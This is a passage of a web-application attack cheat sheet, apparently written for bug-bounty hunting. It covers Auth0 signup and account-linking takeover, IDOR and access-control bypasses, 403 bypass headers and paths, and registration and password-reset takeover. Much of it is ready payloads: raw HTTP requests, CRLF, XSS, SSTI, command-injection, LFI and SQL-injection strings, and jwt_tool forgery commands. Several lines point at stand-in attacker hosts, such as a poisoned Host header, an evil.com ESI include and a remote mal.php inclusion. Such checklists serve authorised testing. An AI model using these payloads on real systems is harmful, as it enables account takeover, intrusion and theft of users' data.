  3. Set up your own SSO instance with an **unverified** account using the victim's email.
  4. Authenticate as the victim; use **org-switching** features to reach the victim's real org/data.
- **Testing**: identify custom SSO at register/login → confirm whether email confirmation is enforced → create test orgs → attempt SSO linkage with an external email → check org-switch + unauthorized data access.

---

# Auth0 Misconfigurations

## Account-Linking ATO (OAuth / "Log in with Google")
- **0-Click**: victim signs up with "Log In with Google" → attacker registers same email + a password → logged in **without confirmation** (auto-linked).
- **1-Click**: victim gets a confirmation email; once victim clicks it, attacker can log in with the password attacker set.

## Self-Registration on Login-Only Targets (signup disabled)
- Intercept a login request (confirm it's Auth0), send to Repeater.
- Change endpoint `/co/authenticate` → **`/dbconnections/signup`**.
- Replace `username` → `email`; set `realm` → `connection`; ensure `client_id`, `email`, `password`, `connection` present.
- `200 OK` with `{"_id":"...","email":"...","email_verified":false}` = signup-restriction bypassed; log in with those creds.

## Account-Linking on OAuth-Only Targets
1. Note the email used for social login (e.g. `testacc2399@gmail.com`); create account via social login.
2. Try email/password signup with same email; intercept the failed request to learn the `connection`/`dbconnection` name.
3. POST to `/dbconnections/signup`:
```http
POST /dbconnections/signup HTTP/2
Host: auth.<target_domain>.com
Content-Type: application/json
Origin: https://auth.<target_domain>.com

{
  "client_id": "XXXXXXXXXXXXXXXXXXXX",
  "email": "testacc2399@gmail.com",
  "password": "testA@123",
  "connection": "app-prod-users",
  "credential_type": "http://auth0.com/oauth/grant-type/password-realm"
}
```
4. Then log in via modified authorize URL forcing the dbconnection:
```
https://auth.<target_domain>.com/authorize?client_id=<client_id>&response_type=token&connection=app-prod-users&prompt=login&scope=openid%20profile%20phone&redirect_uri=<redirect_uri>
```
- If email/password login redirects into the original social-login account → unintended account linkage (ATO).

## Email-Normalization ATO (Unicode)
1. Register `victim@domain.com` / `Password123`; confirm login.
2. Register a **Unicode-variant** email, e.g. `vıctim@domain.com` (dotless/dotted `i`), with a **different** password `Password456`.
3. If Auth0's **Get User Script** doesn't normalize Unicode → duplicate-email check bypassed, account created.
4. Log in with the variant + your password; if it grants access to the original account's data → **Create User Script** normalizes on write, overwriting credentials.
5. Confirm both email variants log into the same user data = account takeover via inconsistent normalization.

---

# Broken Access Control (BAC)

## Core cross-boundary tests
- [ ] Use account-A's Cookie/Authorization-token to access account-B's resources/objects.
- [ ] Use the newsletter-unsubscribe session to access any victim's PII.
- [ ] Use a non-confirmed-email session to access resources that require a confirmed user.

## Play with request/response (ID manipulation)
- [ ] Understand the ID pattern: `Sequential | Encoded | UUID (GUID) | Other`.
- [ ] Change → next/previous value → compute/predict → change data type (string→number) → change method (GET/POST).
- [ ] Duplicate param: `?id=1&id=2`
- [ ] Array form: `?id[]=1&id[]=2`
- [ ] Wildcard: `GET /users/id` → `GET /users/*`
- [ ] Cross-deployment IDs: identify other deployments (hosts) of the target API and reuse IDs.
- [ ] UUID hacking — predictable-GUID tooling (DanaEpp gist / "attacking predictable guids").

## Excessive Data Exposure
- [ ] Does the API return full DB objects with sensitive fields?
- [ ] Compare client-displayed data vs API response — is filtering done client-side?
- [ ] Sniff traffic for sensitive data returned by the API.

## Broken Function-Level Authorization (BFLA)
- [ ] Can a regular user hit admin endpoints?
- [ ] Do different HTTP methods (GET/POST/PUT/DELETE/PATCH) allow level escalation?
- [ ] Enumerate/bruteforce endpoints for unauthorized access.
- [ ] Find forbidden features for low-priv users and try to invoke them.

## Mass Assignment
Enumerate object properties via:
- [ ] API documentation.
- [ ] Data-retrieval endpoints — watch for `?include=user.addresses,user.cards`-style params.
- [ ] Uncover hidden properties / guess from API context.
- [ ] Reverse-engineer available API clients.
- [ ] Use param-miner or Arjun to guess parameters; then tamper param values (see JSON cheat sheet).

## Improper Assets Management
- [ ] Check API docs; missing/outdated host inventory; missing integrated-services inventory; old/unpatched API versions running.

## Generic authz labs (PortSwigger patterns)
- [ ] Unprotected admin panel (source / robots.txt).
- [ ] User role controlled by request parameter / modifiable in profile.
- [ ] User ID controlled by request parameter (predictable, unpredictable, data-leak-in-redirect, password-disclosure variants).
- [ ] URL-based access control circumvented via `X-Original-URL:` / `X-Rewrite-Url:` headers backend honors.
- [ ] Method-based access control circumvented by changing method.
- [ ] Multi-step process with no access control on one step (do privileged action even with a confirmation step).
- [ ] Referer-based access control (backend trusts Referer for sensitive actions).

---

# IDOR (Insecure Direct Object References)

## What/where
- App uses user-supplied input to access objects directly without authz checks → horizontal (same-priv other user) or vertical (higher-priv) escalation.
- Identify user-controlled params in URLs, POST bodies, headers, cookies (`user_id`, `file_id`, etc.); look for IDs exposed in client-side code / API responses.

## Burp workflow (Auth-Analyzer)
1. Capture session cookie / Authorization header / auth token.
2. Load tokens into the **Auth-Analyzer** Burp extension (replays all requests with captured session).
3. Log in as a different user, activate it — a `SAME` tag indicates likely IDOR.
4. Manually verify the request.
5. Assess ID predictability; if unpredictable, find where IDs leak (other API responses).

## IDOR techniques checklist
- [ ] Find & replace IDs in URLs, headers, body: `/users/01 → /users/02`.
- [ ] Parameter pollution: `users=01&users=02`.
- [ ] Special chars / wildcard: `/users/*` → disclose every user.
- [ ] Older API versions: `/api/v3/users/01` → `/api/v1/users/02`.
- [ ] Add extension: `/users/01` → `/users/82.json`.
- [ ] Change request methods: `POST /users/81` → GET/PUT/PATCH/DELETE.
- [ ] Check if `Referer`/headers validate the ID (403 with one Referer, 200 with another).
- [ ] Encrypted IDs: try decrypting via hashes.com.
- [ ] Swap GUID with numeric ID or email: `/users/<uuid>` or `/users/82` or `/users/agb.com`.
- [ ] Try fixed GUIDs: `00000000-0000-0000-0000-000000000000`, `11111111-1111-1111-1111-111111111111`.
- [ ] GUID enumeration via Google dorks, GitHub, Wayback, Burp history.
- [ ] If GUID enum fails, harvest user GUIDs from Signup / Reset-Password / other endpoints.
- [ ] 401/403 bypass: Intruder 50–100 requests with different IDs (`/users/01`..`/users/100`).
- [ ] 403/401 thrown but action still performed — double-check the function executed.
- [ ] Blind IDOR: look at export files, emails, message alerts for indirect disclosure.
- [ ] Chain IDOR with XSS for account takeover.
- [ ] Bruteforce hidden HTTP parameters (arjun / param-miner).
- [ ] Send wildcard instead of an ID.
- [ ] Add the missing object-level param if not present by default.

```
# Object-level authz: add param
GET /api_v1/messages                       -> 200
GET /api_v1/messages?user_id=victim_uuid   -> 200

# HTTP parameter pollution (try both orders)
GET /api_v1/messages?user_id=attacker_id&user_id=victim_id
GET /api_v1/messages?user_id=victim_id&user_id=attacker_id

# Change file type / extension
GET /user_data/2341        -> 401
GET /user_data/2341.json   -> 200
GET /user_data/2341.xml    -> 200
GET /user_data/2341.config -> 200
GET /user_data/2341.txt    -> 200

# JSON parameter pollution
{"userid":1234,"userid":2542}

# Wrap ID in array
{"userid":123}    -> 401
{"userid":[123]}  -> 200

# Wrap ID in nested object
{"userid":123}                 -> 401
{"userid":{"userid":123}}      -> 200

# Outdated API version
GET /v3/users_data/1234 -> 401
GET /v1/users_data/1234 -> 200

# Change HTTP method
GET  /users/delete/victim_id -> 403
POST /users/delete/victim_id -> 200

# Path traversal in object path
POST /users/delete/victim_id          -> 403
POST /users/delete/my_id/..victim_id  -> 200

# Content-Type swap
Content-Type: application/xml  ->  Content-Type: application/json

# Swap non-numeric for numeric id
GET /file?id=90djbkdbkdbd29dd
GET /file?id=302

# Case-vary path for missing function-level access control
GET /admin/profile -> 401
GET /Admin/profile -> 200   (also ADMIN, aDmin, adMin, admIn, admiN ...)

# Decode encoded IDs (base64 email here)
GET /GetUser/dmljdGltQG1haWwuY29t   # victim@mail.com

# Replace parameter NAME (album_id -> account_id)
GET /api/albums?album_id=<id>  ->  GET /api/albums?account_id=<id>
# Burp extension Paramalyzer remembers all params passed to a host.
```
- GraphQL: hunt IDOR via `/graphql` and `/graphql.php?query=`.
- Never ignore hashed/encoded IDs — create multiple accounts to learn the allocation pattern.

## EXIF / Geolocation IDOR (image upload)
- Uploaded image EXIF GPS/device data not stripped → leaks user geolocation + device. Test: upload a known-EXIF jpg (github.com/ianare/exif-samples), open the stored path in exif.regex.info/exif.cgi, confirm EXIF survives.

## Hacking unpredictable IDORs (where to leak IDs)
```
# Wayback CDX
https://web.archive.org/cdx/search/cdx?url=*.test.com/*&output=text&fl=original&collapse=urlkey
# AlienVault OTX
https://otx.alienvault.com/api/v1/indicators/{TYPE}/{DOMAIN}/url_list?limit=500
# URLScan
https://urlscan.io/api/v1/search/?q=domain:{DOMAIN}&size=10000
# VirusTotal
https://www.virustotal.com/vtapi/v2/domain/report?apikey={APIKEY}&domain={DOMAIN}
# Common Crawl: https://commoncrawl.org/
```
- Also: waymore/waybackurls/gau + regex for UUIDs; Google/GitHub search; Referer header leak; browser history; web logs; OAuth "Sign in with" buttons leaking org UUIDs; clickjacking; screen-share leaks; hard-coded UUIDs; predictability flaws (`timestamp + machine ID`); fixed admin UUIDs; leak old UUIDs then brute-force sequentially.

## UUID/GUID version reference
- 128-bit, 5 hyphen groups; version digit = 13th hex (`M`), variant = 17th hex (`N`).

| Hex (M) | UUID version |
|---|---|
| 1 | v1 (time+node, clock often random — **insecure for reset tokens**) |
| 2 | v2 (DCE security) |
| 3 / 5 | name-based |
| 4 | random |
| 0,6-f | unknown |

- **v1 reset-token attack:** harvest a victim UUID, derive timestamp, generate/brute-force valid password-reset token.
- Nil UUID `00000000-0000-0000-0000-000000000000` often used for test/default accounts.

## Vulnerable-vs-secure code patterns
- **IDOR root cause:** retrieve object by user-supplied ID without checking ownership. Fix: derive user from session/JWT (`$_SESSION['user_id']`, `req.session.userId`, `current_user.id`), or `403` when `object.owner != current_user`. Avoid exposing identifiers in URLs.

---

# 403 / 401 Bypass

## Tools
```
github.com/iamj0ker/bypass-403
github.com/channyein1337/403-bypass
github.com/nico989/B1pass3r
github.com/Dheerajmadhukar/4-ZERO-3
```
- Also: dirsearch / content discovery; Wayback to find alternate important paths.

## Header-name bypass (set each to an internal IP, e.g. `127.0.0.1`)
```
X-Original-URL        X-Rewrite-Url       X-Custom-IP-Authorization
X-Forwarded-For       X-Forwarded-Host    X-Forwarded-Server
X-Forwarded-Scheme    X-Forwarded-Port    X-Forwarded-By
X-Forwarded-For-Original  X-Forwarded      X-Forwarder-For
X-Originating-IP      X-Remote-Addr       X-Remote-IP    X-Real-Ip
X-Client-IP           X-Host              X-True-IP
Client-IP  Real-Ip  X-Http-Host-Override  X-Http-Destinationurl
X-Original-Remote-Addr  X-Proxy-Url
Base-Url  Http-Url  Proxy-Host  Proxy-Url  Request-Uri  Uri  Url
Redirect  Referer  Referrer  Refferer
```
- Port values to try with `X-Forwarded-Port`: `443, 4443, 80, 8080, 8443`. Scheme: `http`, `https`.

## URL-path payload bypass (insert between base path and target)
High-value variants — try appending/prepending to the forbidden path:
```
/admin/..;/        /admin..;/         /%2e/admin       /admin/.
/admin%20/         /admin%09          /admin/%2f       /admin#
/admin?            /admin/?           /admin//         //admin//
/admin/%2e%2e%2f   /..;/admin         /admin..%00/     /admin.json
/admin.html        ;/admin            /admin;          /admin/;x
```
Encoded primitives to combine: `%2e`(.) `%2f`(/) `%3b`(;) `%09`(tab) `%20`(space) `%23`(#) `%3f`(?) `%00`(null) `..%2f` `..;/` `%252f`(double-enc /) `%252e`(double-enc .). The source ships a large corpus of `;` `/` `..` `%2f` `%3b` permutations (e.g. `/..;//../`, `;%2f..%2f/../`, `///..;//`) — fuzz the forbidden path with all of them.
- Append-extension trick: `.html`, `.json`, `?.php` to escape path-prefix ACLs.

---

# Registration & Account-Takeover (ATO) Bugs

## Email-parameter manipulation → ATO
```
# parameter pollution
email=victim@mail.com&email=hacker@mail.com
# array of emails
{"email":["victim@mail.com","hacker@mail.com"]}
# carbon copy via CRLF
email=victim@mail.com%0A%0Dcc:hacker@mail.com
email=victim@mail.com%0A%0Dbcc:hacker@mail.com
# separators
email=victim@mail.com,hacker@mail.com
email=victim@mail.com%20hacker@mail.com
email=victim@mail.com|hacker@mail.com
# malformed / no TLD
email=victim          email=victim@xyz
# param-case confusion
email=victim@mail.com&Email=attacker@mail.com
# delimiter injection variants
email@email.com,victim@hack.secry
email@email.com:victim@hack.secry
email@email.com%0d%0avictim@hack.secry
victim@hack.secry%00      victim@hack.secry{{}}
```

## Duplicate registration
- Create 2 accounts identical (username, etc.) but different email → ATO.
- Username collisions: `AdMIn` (case), `admin=`, **SQL truncation** (`admin` + many spaces + `a` when length-limited).
- Email tricks: uppercase, `+1@`, dots, special chars (`%00 %09 %20`), trailing blanks (`test@test.com a`), `victim@gmail.com@attacker.com`, `victim@attacker.com@gmail.com`.

## SQL injection in registration
```
# In email field (filter-bypass)
{"email":"asd'a@a.com"}                                  # rejected
{"email":"asd'or'1'='1@a.com"}                           # accepted
{"email":"\"a'-IF(LENGTH(database())=10,SLEEP(7),0)or'1'='1\"@a.com"}  # time-based blind
```
- Insert-statement abuse: register an object named as the "master object" (`admin`, `AdMIn`, `admin=`, SQL-truncation `admin   a`) to overwrite/modify the existing privileged user.

## OAuth takeover checks
- [ ] `redirect_uri` → Open Redirect / XSS.
- [ ] `response_type=token` exists?
- [ ] Missing `state` → CSRF; predictable `state`; is `state` actually verified?

## Change-email feature
- [ ] Change to an already-registered email.
- [ ] Change to an unregistered email, then trigger reset password → Pre-ATO.

## Misc registration checks
- [ ] Disposable emails accepted? Long password (>200) → DoS. Rate limits on account creation. `username@burp_collab.net` → analyze callback.

## Password-reset takeover
- **Token leak via Referrer:** request reset → click link (don't change pw) → click a 3rd-party link → check Referer header leaks the token.
- **Reset poisoning:** inject `Host: attacker.com` / `X-Forwarded-Host: attacker.com` into the reset request → reset URL points to attacker domain with victim token.
- **Weak reset token:** check expiry / reuse / predictability based on `Timestamp, UserID, Email, Name, DOB, number-only, short alphanumeric sequence`.
- **Username-collision reset:** register username with leading/trailing whitespace (`"admin "`), request reset, use the token to reset the real victim.
- **Token leakage in response:** intercept signup / forgot-password, then intercept the *response* (Burp: action → do intercept response) — look for link/token/OTP. Also check API endpoints and JS files for leaked tokens.
- **IDOR on change-password:** `POST /api/changepass` with `{"email":"victim@email.com","password":"securepwd"}`.

## XSS / CSRF → ATO
- XSS: find XSS on app or `*.domain.com` subdomain (parent-scoped cookies) → leak session cookie → authenticate as user.
- CSRF: target Change-Password / Email-Change / Security-Question with an auto-submit HTML form.

## ATO via JWT
```
# multiple test cases
python3 jwt_tool.py -t https://api.example.com/api/endpoint -rh "Authorization: Bearer [JWT]" -M at
# brute-force secret
python3 jwt_tool.py <JWT> -C -d <Wordlist>
# alg=none
python3 jwt_tool.py <JWT> -X a
# RS256 -> HS256 confusion
python3 jwt_tool.py <JWT> -S hs256 -k public.pem
# kid injection
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../dev/null" -S hs256 -p ""
# recover public key from 2 tokens
github.com/silentsignal/rsa_sign2n
```
- [ ] Edit JWT user-id/email; check signature actually validated; TTL/expiry; sensitive data in payload; HMAC constant-time; per-env key separation.

## MFA/OTP bypass & auth-bypass via response manipulation
- [ ] Response manipulation; enable 2FA without verifying email; IDOR; 2FA code leaked in response; missing 2FA code-integrity validation; referrer-check / direct-request bypass; no brute-force protection; race condition; disable 2FA via CSRF; OTP-replay by repeating Repeater submissions; no rate limit.
```
# Auth/OTP response manipulation
{"code":"invalid_credentials"} -> {"code":"valid_credentials"}
{"verify":"false"}             -> {"verify":"true"}
```

## Other ATO vectors
- Request smuggling → full ATO (`smuggler.py -u <URL>` / `cat hosts.txt | python3 smuggler.py`).
- SSRF → ATO; remote session fixation → ATO.

---

# Parameters — Manual Testing

## Automation
```bash
python3 ParamSpider/paramspider.py -d target | kxss
cat subdomains.txt | gau | grep "?" | kxss
Arjun -u host.com -w Wordlists/Param-Miner.txt           # param brute-force
Dalfox url host.com?parameters=xss
nuclei -l parameters.txt -t nuclei_templates/ -et nuclei_templates/waf -et nuclei_templates/others
# Directory traversal automation (DotDotPwn)
dotdotpwn -m http-url -u "https://host/en/images/TRAVERSAL" -f "/???/??ss??" -k "root" -d 20 -b -e "%00.png"
dotdotpwn -m http-url -u "https://host/en/images/TRAVERSAL" -f "etc/passwd" -k "root" -d 20 -b
```

## Per-parameter injection payloads
- **XSS**
```
<img src=x onerror=alert("XSS")>
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```
- **Open Redirect → SSRF**
```
www.whitelisted.com.evil.com
//google.com
https://evil.com
javascript:alert(1)
# Homograph attack (HackerOne #59372)
```
- **CSTI**: `{{7*7}}` `[7*7]` `{{constructor.constructor('alert(document.cookie)')()}}`
- **SSTI → RCE**: `{{7*7}}${7*7}<%= 7*7 %>${{7*7}}#{7*7}${{<%[%'"}}%\`
- **Command Injection**
```
1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}
/*$(sleep 5)`sleep 5``*/-sleep(5)-'/*$(sleep 5)`sleep 5` #*/-sleep(5)||'"||sleep(5)||"/*`*/
```
- **CRLF**
```
%0d%0aLocation:%20http://attacker.com
%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert(document.domain)%3C/script%3E
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E
```
- **HTML Injection (dangling markup)**: `<br>lol<b><h1>THIS IS AN INJECTED TITLE</h1>`
- **LFI**
```
/etc/passwd   /etc/hostname   ../../../../../../etc/hosts
..\..\..\..\..\..\etc/hosts
C:/windows/system32/drivers/etc/hosts
../../../../../../windows/system32/drivers/etc/hosts
http://x.burpcollab.com/mal.php   \\x.burpcollab.com/mal.php
```
- **ReDoS**: `(\w*)+$` `([a-zA-Z]+)*$` `((a+)+)+$`
- **SSI/ESI**
```
<!--#echo var="DATE_LOCAL" --><!--#exec cmd="ls" --><esi:include src=http://evil.com/>
x=<esi:assign name="var1" value="'cript'"/><s<esi:vars name="$(var1)"/>>alert(1)</s<esi:vars name="$(var1)"/>>
```
- **XSLT SSI**: `<xsl:value-of select="system-property('xsl:version')" />` + `<esi:include src=... stylesheet=...>`
- **SQLi (blind, via header)**: `X-Forwarded-For: 0'XOR(if(now()=sysdate(),sleep(10),0))XOR'Z`

---

# JSON Request Testing (auth/login fuzz cheat sheet)

Fuzz login/auth JSON bodies with type/structure confusion to break parsers, auth logic, and NoSQL queries:
- **Type confusion:** numbers (`{"login":123,"password":456}`), booleans (`true/false`), arrays (`["admin"]`, nested `[["admin"]]`), objects (`{"username":"admin"}`), `null`, `undefined`.
- **NoSQL/operator injection:** `{"login":{"$oid":"507c7f79bcf86cd7994f6c0e"}, ...}`.
- **Repeated keys:** `{"login":"admin","login":"user","password":"password"}` (last-wins parser differential).
- **Missing/empty/swapped keys:** drop `login` or `password`; `{"admin":"login",...}`; empty key `{"":"admin"}`; empty values `{"login":,"password":}`.
- **Encoding tricks:** unicode escapes `ad...`, octal `\141\144\155\151\156`, hex strings `0xabc`, base64 values (`YWRtaW4=`/`cGFzc3dvcmQ=`), scientific notation `1e100`, huge ints `12345678901234567890`, leading zeros `000123`.
- **Control/whitespace chars:** ` ` null byte, `\b\f\n\r\t\v\0`, zero-width space `U+200B`, zero-width joiner `U+200D`, tabs/newlines in values.
- **Injection content:** SQLi `{"login":"admin' --"}`, JSON-in-string `{"login":"{\"injection\":\"value\"}"}`, env vars `${USER}`/`${PASS}`, special-char strings (`@#$%^&*`, backticks, `+`, `=`, `*`).
- **Malformation:** single quotes instead of double, missing colon `{"login" "admin"}`, trailing junk `{...}@@@@@}`, JSON comments `{/*...*/}`, overlong keys/values (`"a"*10000`).
- **Content-Type swap:** resend as `text/plain` or `application/x-www-form-urlencoded` (`login=test&password=test`) to dodge JSON validation.
